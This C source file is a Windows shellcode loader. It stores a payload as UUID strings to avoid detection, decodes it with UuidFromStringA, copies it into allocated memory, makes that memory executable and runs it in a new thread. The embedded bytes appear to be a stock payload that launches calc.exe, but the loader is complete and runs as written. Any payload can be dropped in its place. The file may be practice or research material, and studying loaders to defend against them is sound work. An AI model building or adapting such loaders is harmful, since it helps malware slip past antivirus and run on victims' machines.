#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <rpc.h>

#pragma comment(lib, "Rpcrt4.lib")

BOOL UuidDeobfuscation(
    const CHAR* UuidArray[],
    SIZE_T count,
    PBYTE* ppData,
    SIZE_T* pSize)
{
    SIZE_T totalSize = count * 16;

    PBYTE buffer = (PBYTE)HeapAlloc(
        GetProcessHeap(),
        HEAP_ZERO_MEMORY,
        totalSize);

    if (!buffer)
        return FALSE;

    PBYTE tmp = buffer;

    for (SIZE_T i = 0; i < count; i++)
    {
        if (UuidFromStringA(
            (RPC_CSTR)UuidArray[i],
            (UUID*)tmp) != RPC_S_OK)
        {
            HeapFree(GetProcessHeap(), 0, buffer);
            return FALSE;
        }

        tmp += 16;
    }

    *ppData = buffer;
    *pSize = totalSize;
    return TRUE;
}

const char* payload[] = {
    "E48348FC-E8F0-00C0-0000-415141505251",
    "D2314856-4865-528B-6048-8B5218488B52",
    "728B4820-4850-B70F-4A4A-4D31C94831C0",
    "7C613CAC-2C02-4120-C1C9-0D4101C1E2ED",
    "48514152-528B-8B20-423C-4801D08B8088",
    "48000000-C085-6774-4801-D0508B481844",
    "4920408B-D001-56E3-48FF-C9418B348848",
    "314DD601-48C9-C031-AC41-C1C90D4101C1",
    "F175E038-034C-244C-0845-39D175D85844",
    "4924408B-D001-4166-8B0C-48448B401C49",
    "8B41D001-8804-0148-D041-5841585E595A",
    "59415841-5A41-8348-EC20-4152FFE05841",
    "8B485A59-E912-FF57-FFFF-5D48BA010000",
    "00000000-4800-8D8D-0101-000041BA318B",
    "D5FF876F-F0BB-A2B5-5641-BAA695BD9DFF",
    "C48348D5-3C28-7C06-0A80-FBE07505BB47",
    "6A6F7213-5900-8941-DAFF-D563616C632E",
    "00657865-0B00-0B0B-0B0B-0B0B0B0B0B0B"
};

SIZE_T count = sizeof(payload) / sizeof(payload[0]);

int main() {

    PBYTE decoded = NULL;
    SIZE_T decodedSize = 0;

    printf("[i] Injecting Shellcode The Local Process Of Pid: %d \n", GetCurrentProcessId());
    printf("[#] Press <Enter> To Decrypt ... ");
    getchar();

    if (!UuidDeobfuscation(payload, count, &decoded, &decodedSize))
    {
        return -1;
    }

    printf("[i] Deobfuscated Payload At : 0x%p Of Size : %d \n", decoded, decodedSize);

    PVOID pShellcodeAddress = VirtualAlloc(NULL, decodedSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (pShellcodeAddress == NULL) {
        printf("[!] VirtualAlloc Failed With Error : %d \n", GetLastError());
        return -1;
    }
    printf("[i] Allocated Memory At : 0x%p \n", pShellcodeAddress);

    printf("[#] Press <Enter> To Write Payload ... ");
    getchar();
    memcpy(pShellcodeAddress, decoded, decodedSize);
    memset(decoded, '\0', decodedSize);

    DWORD dwOldProtection = NULL;

    if (!VirtualProtect(pShellcodeAddress, decodedSize, PAGE_EXECUTE_READWRITE, &dwOldProtection)) {
        printf("[!] VirtualProtect Failed With Error : %d \n", GetLastError());
        return -1;
    }


    printf("[#] Press <Enter> To Run ... ");
    getchar();
    if (CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)pShellcodeAddress, NULL, NULL, NULL) == NULL) {
        printf("[!] CreateThread Failed With Error : %d \n", GetLastError());
        return -1;
    }

    HeapFree(GetProcessHeap(), 0, decoded);
    printf("[#] Press <Enter> To Quit ... ");
    getchar();
    return 0;
}
